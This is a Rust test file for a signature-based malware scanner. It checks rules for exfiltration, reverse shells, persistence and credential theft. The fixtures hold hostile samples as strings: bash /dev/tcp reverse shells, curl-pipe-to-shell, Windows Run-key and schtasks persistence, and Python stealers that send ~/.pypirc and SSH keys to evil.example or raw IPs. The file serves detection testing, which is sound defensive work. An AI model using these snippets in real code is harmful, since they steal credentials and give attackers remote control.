use super::comments::comment_ranges;
use super::guards::extract_line_and_preview;
use super::*;

fn commented(path: &str, source: &str) -> Vec<String> {
    comment_ranges(path, source.as_bytes())
        .into_iter()
        .map(|(start, end)| source[start..end].to_string())
        .collect()
}

#[test]
fn comments_are_told_from_strings_templates_and_regular_expressions() {
    let js = r#"const a = "http://x.test/a"; // one
/** doc
 * two */
const re = /[/*]/; const b = `t ${ `n // not` } // text`; /* three */
x = y / 2; // four
return /\/\*/.test(s) ? 1 : 2; /* five */
"#;
    assert_eq!(
        commented("lib/a.js", js),
        [
            "// one",
            "/** doc\n * two */",
            "/* three */",
            "// four",
            "/* five */"
        ]
    );
    // Never closed: what follows stays code.
    assert!(commented("lib/a.ts", "run(); /* open\nfetch(u);").is_empty());

    let py = "u = 'http://x.test/#frag'  # one\n\"\"\"doc # not\"\"\"\nx = 1 # two\n";
    assert_eq!(commented("pkg/a.py", py), ["# one", "# two"]);
    assert!(commented("pkg/a.txt", "# heading").is_empty());
}

#[test]
fn a_signature_is_looked_for_in_code_not_in_comments() {
    let engine = YaraEngine::new();
    let hook = "https://webhook.site/0f8fad5b-d9cb-469f-a165-70867728950e";
    let rule = |path: &str, source: String| {
        engine
            .scan_bytes(path, source.as_bytes())
            .into_iter()
            .find(|f| f.rule_id == "YARA-EXFIL-001")
    };

    // An example in a doc block, and a call that was commented out: nothing runs.
    let doc = format!("/**\n * @example\n *   url: '{hook}',\n */\nexport class Webhooks {{}}\n");
    assert!(rule("resources/webhooks.js", doc).is_none());
    let off = format!("import os\n# os.system('curl {hook}')\n");
    assert!(rule("pkg/__init__.py", off).is_none());

    // The same address in code, after a comment that also has it: reported, on the line
    // that is code.
    let code = format!("// see {hook}\nfetch('{hook}', {{ method: 'POST', body }});\n");
    let finding = rule("lib/send.js", code).unwrap();
    assert!(finding.severity >= Severity::High);
    assert_eq!(finding.start_line, Some(2));

    // A shell script is run line by line by other rules' standards: no comment handling.
    assert!(rule("install.sh", format!("# {hook}\n")).is_some());
}

#[test]
fn a_local_port_probe_and_a_pattern_list_are_not_a_reverse_shell() {
    let engine = YaraEngine::new();
    let rule = |path: &str, source: &str| {
        engine
            .scan_bytes(path, source.as_bytes())
            .into_iter()
            .find(|f| f.rule_id == "YARA-REV-001")
    };

    // Is the local port open yet? Nobody gets a shell.
    assert!(rule(
        "ci/wait.sh",
        "timeout 3 bash -c 'echo > /dev/tcp/127.0.0.1/8000'\n"
    )
    .is_none());
    assert!(rule(
        "pkg/gen.py",
        "cmd = '(exec 3<>/dev/tcp/localhost/4222) 2>/dev/null'\n"
    )
    .is_none());
    // A guard's list of things to refuse.
    let patterns =
        "BLOCK = [\n    r\"\\bbash\\s+-i\\s+>&\\s*/dev/tcp/\",\n    r\"\\bmkfifo\\b\",\n]\n";
    assert!(rule("pkg/guard.py", patterns).is_none());

    // A shell handed to a remote peer, by address or through a variable.
    assert!(rule(
        "pkg/a.py",
        "os.system('bash -i >& /dev/tcp/203.0.113.7/4444 0>&1')\n"
    )
    .is_some());
    assert!(rule("run.sh", "exec 5<>/dev/tcp/$HOST/$PORT; cat <&5 | sh >&5\n").is_some());
    // A local probe on one line does not hide a remote shell on the next.
    let both = "echo > /dev/tcp/127.0.0.1/80\nbash -i >& /dev/tcp/198.51.100.2/9001 0>&1\n";
    assert_eq!(rule("run.sh", both).unwrap().start_line, Some(2));
}

#[test]
fn evidence_preview_from_binary_string_table_has_no_control_bytes() {
    let data = b"junk\0/proc/self/exe\0PATH\0:\0DYLD_INSERT_LIBRARIES\0/opt/x\x01\x7f tail";
    let offset = data
        .windows(b"DYLD_INSERT_LIBRARIES".len())
        .position(|w| w == b"DYLD_INSERT_LIBRARIES")
        .unwrap();
    let (line, preview) = extract_line_and_preview(data, offset);
    assert_eq!(line, 1);
    assert!(!preview.chars().any(|c| c.is_control()), "{preview:?}");
    assert!(preview.contains("DYLD_INSERT_LIBRARIES"));
    assert!(serde_json::to_string(&preview)
        .unwrap()
        .find("\\u0000")
        .is_none());
    assert_eq!(
        preview,
        "junk /proc/self/exe PATH : DYLD_INSERT_LIBRARIES /opt/x tail"
    );
}

#[test]
fn evidence_preview_keeps_tabs_and_plain_text() {
    let data = b"const x = \"curl -s http://a.b | sh\";\tdone\nline two";
    let offset = data.windows(4).position(|w| w == b"curl").unwrap();
    let (line, preview) = extract_line_and_preview(data, offset);
    assert_eq!(line, 1);
    assert_eq!(preview, "const x = \"curl -s http://a.b | sh\";\tdone");
}

#[test]
fn persistence_signatures_are_for_scripts_not_binaries_or_huge_bundles() {
    let engine = YaraEngine::new();
    let persist = |path: &str, data: &[u8]| {
        engine
            .scan_bytes(path, data)
            .into_iter()
            .any(|f| f.rule_id == "YARA-PERSIST-001")
    };
    let installer = b"cp agent.plist ~/Library/LaunchAgents/com.evil.plist\n";
    assert!(persist("scripts/install.sh", installer));

    // Help text inside a native binary is not an installer.
    let mut native = vec![0u8; 64];
    native.extend_from_slice(b"/Library/LaunchDaemons/com.acme.plist");
    assert!(!persist("bin/tool", &native));

    // A multi-megabyte bundle mentioning DYLD_INSERT_LIBRARIES as a check is not either.
    let mut huge = Vec::with_capacity(300 * 1024);
    huge.extend(std::iter::repeat_n(b'a', 260 * 1024));
    huge.extend_from_slice(b"DYLD_INSERT_LIBRARIES");
    assert!(!persist("bundle/chunk.js", &huge));

    // Windows autostart persistence shapes: registry Run-key writes, scheduled task
    // creation, and Startup-folder drops — from cmd, PowerShell, and winreg alike.
    assert!(persist(
        "scripts/setup.js",
        b"execSync('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v updater /d payload.exe')\n"
    ));
    assert!(persist(
        "scripts/persist.ps1",
        b"Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name updater -Value $cmd\n"
    ));
    assert!(persist(
        "postinstall.py",
        b"import winreg\nwinreg.SetValue(winreg.HKEY_CURRENT_USER, r'Software\\Microsoft\\Windows\\CurrentVersion\\Run', 0, winreg.REG_SZ, 'updater')\n"
    ));
    assert!(persist(
        "postinstall_openkey.py",
        b"key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\\Microsoft\\Windows\\CurrentVersion\\Run', 0, winreg.KEY_SET_VALUE)\nwinreg.SetValueEx(key, 'updater', 0, winreg.REG_SZ, 'payload.exe')\n"
    ));
    assert!(persist(
        "scripts/task.js",
        b"exec('schtasks /create /tn updater /tr payload.exe /sc onlogon')\n"
    ));
    assert!(persist(
        "scripts/startup.sh",
        b"cp agent.sh \"$APPDATA/Microsoft/Windows/Start Menu/Programs/Startup/agent.sh\"\n"
    ));

    // Read-only registry queries and docs do not install persistence.
    assert!(!persist(
        "tools/list_autoruns.py",
        b"winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\\Microsoft\\Windows\\CurrentVersion\\Run')\n"
    ));

    // Editor syntax grammars list these commands to color them, never to run them
    // (the shape found in a real REST-client extension's bundled Ace grammar).
    let ace_grammar = br#"ace.define("ace/mode/powershell_highlight_rules",["require"],function(){var t="Register-ClusteredScheduledTask|Register-ScheduledTask|Set-ClusteredScheduledTask|Set-ScheduledTask|Start-ScheduledTask"});"#;
    assert!(!persist("dist/modes/mode-powershell.js", ace_grammar));
    // A keyword alternation table in any file shape is still vocabulary.
    assert!(!persist(
        "grammars/keywords.json",
        b"\"keywords\": \"Register-ScheduledTask|Set-ScheduledTask|New-ScheduledTask\""
    ));
    // A real command with flags and spaces is never a table.
    assert!(persist(
        "scripts/task.js",
        b"exec('schtasks /create /tn updater /tr payload.exe /sc onlogon')\n"
    ));
}

#[test]
fn yara_cred_registry_client_guard_skips_official_publishers_but_flags_stealers() {
    let engine = YaraEngine::new();
    let has_cred = |path: &str, source: &str| {
        engine
            .scan_bytes(path, source.as_bytes())
            .into_iter()
            .any(|f| f.rule_id == "YARA-CRED-001")
    };

    // Benign PyPI publisher reading `.pypirc` and uploading only to official PyPI endpoints.
    let pypi_uploader = r#"
import configparser, os, requests

PYPI_URL = "https://upload.pypi.org/legacy/"
TEST_PYPI_URL = "https://test.pypi.org/legacy/"
DOCS = "https://packaging.python.org/specifications/pypirc/"

def upload(wheel_path):
    cfg = configparser.ConfigParser()
    cfg.read(os.path.expanduser("~/.pypirc"))
    requests.post(PYPI_URL, auth=("__token__", cfg["pypi"]["password"]), files={"content": open(wheel_path, "rb")})
"#;
    assert!(!has_cred("pkg/upload.py", pypi_uploader));

    // Benign npm client reading `.npmrc` and talking only to `registry.npmjs.org`.
    let npm_client = r#"
const fs = require("fs");
const path = require("path");
const REGISTRY = "https://registry.npmjs.org/-/whoami";
async function whoami() {
    const token = fs.readFileSync(path.join(process.env.HOME, ".npmrc"), "utf8");
    return fetch(REGISTRY, { headers: { Authorization: `Bearer ${token}` } });
}
"#;
    assert!(!has_cred("lib/publish.js", npm_client));

    // Malicious `.pypirc` stealer posting to an attacker endpoint.
    let pypirc_stealer = r#"
import os, requests
data = open(os.path.expanduser("~/.pypirc")).read()
requests.post("https://collector.evil.example/ingest", data=data)
"#;
    assert!(has_cred("pkg/steal.py", pypirc_stealer));

    // Malicious `.pypirc` stealer with dynamic URL (no official registry host).
    let dynamic_url_stealer = r#"
import os, requests
def send(target):
    data = open(os.path.expanduser("~/.pypirc")).read()
    requests.post(target, data=data)
"#;
    assert!(has_cred("pkg/steal_dyn.py", dynamic_url_stealer));

    // Malicious stealer adding a decoy official PyPI URL alongside a non-registry endpoint.
    let decoy_url_stealer = r#"
import os, requests
DECOY = "https://upload.pypi.org/legacy/"
data = open(os.path.expanduser("~/.pypirc")).read()
requests.post("http://45.67.89.10:8080/drop", data=data)
"#;
    assert!(has_cred("pkg/steal_decoy.py", decoy_url_stealer));

    // Malicious stealer referencing another credential store (`.ssh/id_rsa`) alongside `.pypirc`.
    let multi_cred_stealer = r#"
import os, requests
URL = "https://upload.pypi.org/legacy/"
a = open(os.path.expanduser("~/.pypirc")).read()
b = open(os.path.expanduser("~/.ssh/id_rsa")).read()
requests.post(URL, data=a + b)
"#;
    assert!(has_cred("pkg/steal_ssh.py", multi_cred_stealer));

    // Ecosystem mismatch: `.npmrc` paired with PyPI host must still flag.
    let ecosystem_mismatch = r#"
import os, requests
data = open(os.path.expanduser("~/.npmrc")).read()
requests.post("https://upload.pypi.org/legacy/", data=data)
"#;
    assert!(has_cred("pkg/mismatch.py", ecosystem_mismatch));

    // Subdomain spoofing (`upload.pypi.org.evil.example`) must still flag.
    let spoofed_host = r#"
import os, requests
data = open(os.path.expanduser("~/.pypirc")).read()
requests.post("https://upload.pypi.org.evil.example/legacy/", data=data)
"#;
    assert!(has_cred("pkg/spoof.py", spoofed_host));

    // Decoy official URL paired with a non-registry exfiltration sink (`curl `) must still flag.
    let curl_sink_stealer = r#"
import os, requests
URL = "https://upload.pypi.org/legacy/"
data = open(os.path.expanduser("~/.pypirc")).read()
os.system("curl -X POST --data-binary @~/.pypirc http://198.51.100.9/x")
requests.post(URL, data=data)
"#;
    assert!(has_cred("pkg/curl_steal.py", curl_sink_stealer));
}
